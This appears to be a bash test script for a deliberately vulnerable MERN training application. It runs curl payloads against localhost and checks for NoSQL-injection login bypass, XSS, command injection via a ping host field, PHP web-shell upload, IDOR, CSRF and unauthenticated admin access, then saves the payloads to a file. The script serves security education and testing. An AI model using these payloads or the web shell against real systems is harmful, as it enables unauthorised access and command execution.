#!/bin/bash

# Vulnerable MERN Stack Application - Security Testing Script
# This script provides automated testing for the intentional vulnerabilities

echo "🔒 Vulnerable MERN Stack Application - Security Testing Script"
echo "⚠️  WARNING: This script is for educational purposes only!"
echo ""

# Colors for output
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
NC='\033[0m' # No Color

# Configuration
API_BASE="http://localhost:5000"
FRONTEND_URL="http://localhost:3000"
TEST_USER="testuser"
TEST_EMAIL="test@example.com"
TEST_PASSWORD="testpass123"

# Test results
TESTS_PASSED=0
TESTS_FAILED=0
TOTAL_TESTS=0

# Function to run a test
run_test() {
    local test_name="$1"
    local test_command="$2"
    local expected_result="$3"
    
    echo -e "${BLUE}Testing: ${test_name}${NC}"
    TOTAL_TESTS=$((TOTAL_TESTS + 1))
    
    if eval "$test_command" > /dev/null 2>&1; then
        echo -e "${GREEN}✓ PASSED: ${test_name}${NC}"
        TESTS_PASSED=$((TESTS_PASSED + 1))
    else
        echo -e "${RED}✗ FAILED: ${test_name}${NC}"
        TESTS_FAILED=$((TESTS_FAILED + 1))
    fi
    echo ""
}

# Function to check if server is running
check_server() {
    echo -e "${YELLOW}Checking if server is running...${NC}"
    if curl -s "$API_BASE/api/users" > /dev/null; then
        echo -e "${GREEN}✓ Server is running${NC}"
        return 0
    else
        echo -e "${RED}✗ Server is not running. Please start the server first.${NC}"
        echo "Run: npm run dev"
        exit 1
    fi
}

# Function to test NoSQL injection
test_nosql_injection() {
    echo -e "${YELLOW}=== Testing NoSQL Injection ===${NC}"
    
    # Test 1: Basic authentication bypass
    run_test "NoSQL Injection - Basic Bypass" \
        "curl -s -X POST '$API_BASE/api/auth/login' \
        -H 'Content-Type: application/json' \
        -d '{\"username\": {\"\$ne\": null}, \"password\": {\"\$ne\": null}}' \
        | grep -q 'token'" \
        "Should return authentication token"
    
    # Test 2: Regex-based extraction
    run_test "NoSQL Injection - Regex Extraction" \
        "curl -s -X POST '$API_BASE/api/auth/login' \
        -H 'Content-Type: application/json' \
        -d '{\"username\": {\"\$regex\": \".*\"}, \"password\": {\"\$regex\": \".*\"}}' \
        | grep -q 'token'" \
        "Should return authentication token"
}

# Function to test XSS vulnerabilities
test_xss() {
    echo -e "${YELLOW}=== Testing Cross-Site Scripting (XSS) ===${NC}"
    
    # Test 1: Stored XSS in comments
    run_test "XSS - Stored XSS in Comments" \
        "curl -s -X POST '$API_BASE/api/comments' \
        -H 'Content-Type: application/json' \
        -d '{\"content\": \"<script>alert(\\\"XSS\\\")</script>\", \"postId\": \"507f1f77bcf86cd799439011\", \"authorId\": \"507f1f77bcf86cd799439011\"}' \
        | grep -q 'script'" \
        "Should accept script tags without sanitization"
    
    # Test 2: Reflected XSS in search
    run_test "XSS - Reflected XSS in Search" \
        "curl -s '$API_BASE/api/posts?search=<script>alert(\\\"XSS\\\")</script>' \
        | grep -q 'script'" \
        "Should reflect script tags in search results"
}

# Function to test command injection
test_command_injection() {
    echo -e "${YELLOW}=== Testing Command Injection ===${NC}"
    
    # Test 1: Basic command execution
    run_test "Command Injection - Basic Command" \
        "curl -s -X POST '$API_BASE/api/ping' \
        -H 'Content-Type: application/json' \
        -d '{\"host\": \"google.com; whoami\"}' \
        | grep -q 'whoami'" \
        "Should execute whoami command"
    
    # Test 2: System information gathering
    run_test "Command Injection - System Info" \
        "curl -s -X POST '$API_BASE/api/ping' \
        -H 'Content-Type: application/json' \
        -d '{\"host\": \"google.com && uname -a\"}' \
        | grep -q 'Linux'" \
        "Should execute uname command"
}

# Function to test file upload vulnerabilities
test_file_upload() {
    echo -e "${YELLOW}=== Testing File Upload Vulnerabilities ===${NC}"
    
    # Create a test PHP file
    echo "<?php system(\$_GET['cmd']); ?>" > /tmp/test.php
    
    # Test 1: Upload malicious PHP file
    run_test "File Upload - Malicious PHP Upload" \
        "curl -s -X POST '$API_BASE/api/upload/single' \
        -F 'file=@/tmp/test.php' \
        | grep -q 'uploaded successfully'" \
        "Should accept PHP files without validation"
    
    # Clean up
    rm -f /tmp/test.php
}

# Function to test IDOR vulnerabilities
test_idor() {
    echo -e "${YELLOW}=== Testing Insecure Direct Object References ===${NC}"
    
    # Test 1: Access any user profile
    run_test "IDOR - Access Any User Profile" \
        "curl -s '$API_BASE/api/users/507f1f77bcf86cd799439011' \
        | grep -q 'username'" \
        "Should return user data without authentication"
    
    # Test 2: Access user posts
    run_test "IDOR - Access User Posts" \
        "curl -s '$API_BASE/api/users/507f1f77bcf86cd799439011/posts' \
        | grep -q 'title'" \
        "Should return user posts without authorization"
}

# Function to test CSRF vulnerabilities
test_csrf() {
    echo -e "${YELLOW}=== Testing Cross-Site Request Forgery ===${NC}"
    
    # Test 1: CSRF on user update
    run_test "CSRF - User Profile Update" \
        "curl -s -X PUT '$API_BASE/api/users/507f1f77bcf86cd799439011' \
        -H 'Content-Type: application/json' \
        -d '{\"profile\": {\"firstName\": \"Hacked\"}}' \
        | grep -q 'updated successfully'" \
        "Should allow profile update without CSRF protection"
}

# Function to test admin panel vulnerabilities
test_admin_panel() {
    echo -e "${YELLOW}=== Testing Admin Panel Vulnerabilities ===${NC}"
    
    # Test 1: Unauthorized admin access
    run_test "Admin Panel - Unauthorized Access" \
        "curl -s '$API_BASE/api/admin/dashboard' \
        | grep -q 'totalUsers'" \
        "Should allow admin access without authentication"
    
    # Test 2: User management without auth
    run_test "Admin Panel - User Management" \
        "curl -s '$API_BASE/api/admin/users' \
        | grep -q 'username'" \
        "Should return all users without authorization"
}

# Function to test session management
test_session_management() {
    echo -e "${YELLOW}=== Testing Session Management ===${NC}"
    
    # Test 1: Weak session cookies
    run_test "Session Management - Weak Cookies" \
        "curl -s -I '$API_BASE/api/auth/login' \
        -H 'Content-Type: application/json' \
        -d '{\"username\": \"admin\", \"password\": \"admin123\"}' \
        | grep -q 'HttpOnly'" \
        "Should have HttpOnly cookies (this should fail)"
}

# Function to test information disclosure
test_information_disclosure() {
    echo -e "${YELLOW}=== Testing Information Disclosure ===${NC}"
    
    # Test 1: Verbose error messages
    run_test "Information Disclosure - Verbose Errors" \
        "curl -s '$API_BASE/api/nonexistent' \
        | grep -q 'stack'" \
        "Should expose stack traces in errors"
}

# Function to generate test report
generate_report() {
    echo -e "${YELLOW}=== Test Report ===${NC}"
    echo "Total Tests: $TOTAL_TESTS"
    echo -e "Passed: ${GREEN}$TESTS_PASSED${NC}"
    echo -e "Failed: ${RED}$TESTS_FAILED${NC}"
    
    if [ $TESTS_FAILED -eq 0 ]; then
        echo -e "${GREEN}All vulnerabilities are present and exploitable!${NC}"
    else
        echo -e "${YELLOW}Some tests failed. Check server status and configuration.${NC}"
    fi
    
    echo ""
    echo -e "${BLUE}Note: This script tests for the presence of vulnerabilities.${NC}"
    echo -e "${BLUE}In a secure application, most of these tests should FAIL.${NC}"
}

# Function to create test payloads file
create_payloads_file() {
    echo -e "${YELLOW}Creating test payloads file...${NC}"
    
    cat > test_payloads.txt << EOF
# Vulnerable MERN Stack Application - Test Payloads

## NoSQL Injection Payloads
curl -X POST '$API_BASE/api/auth/login' \\
  -H 'Content-Type: application/json' \\
  -d '{"username": {"\$ne": null}, "password": {"\$ne": null}}'

## XSS Payloads
curl -X POST '$API_BASE/api/comments' \\
  -H 'Content-Type: application/json' \\
  -d '{"content": "<script>alert(\"XSS\")</script>", "postId": "507f1f77bcf86cd799439011", "authorId": "507f1f77bcf86cd799439011"}'

## Command Injection Payloads
curl -X POST '$API_BASE/api/ping' \\
  -H 'Content-Type: application/json' \\
  -d '{"host": "google.com; whoami"}'

## File Upload Payloads
echo '<?php system(\$_GET["cmd"]); ?>' > test.php
curl -X POST '$API_BASE/api/upload/single' -F 'file=@test.php'

## IDOR Payloads
curl '$API_BASE/api/users/507f1f77bcf86cd799439011'
curl '$API_BASE/api/users/507f1f77bcf86cd799439011/posts'

## CSRF Payloads
curl -X PUT '$API_BASE/api/users/507f1f77bcf86cd799439011' \\
  -H 'Content-Type: application/json' \\
  -d '{"profile": {"firstName": "Hacked"}}'

## Admin Panel Payloads
curl '$API_BASE/api/admin/dashboard'
curl '$API_BASE/api/admin/users'

EOF
    
    echo -e "${GREEN}Test payloads saved to test_payloads.txt${NC}"
}

# Main execution
main() {
    echo "Starting security testing..."
    echo ""
    
    # Check if server is running
    check_server
    
    # Run all tests
    test_nosql_injection
    test_xss
    test_command_injection
    test_file_upload
    test_idor
    test_csrf
    test_admin_panel
    test_session_management
    test_information_disclosure
    
    # Generate report
    generate_report
    
    # Create payloads file
    create_payloads_file
    
    echo -e "${YELLOW}Testing complete!${NC}"
    echo -e "${BLUE}For detailed exploitation guides, see docs/EXPLOITATION_GUIDE.md${NC}"
    echo -e "${BLUE}For vulnerability fixes, see docs/FIXES_GUIDE.md${NC}"
}

# Run main function
main "$@"
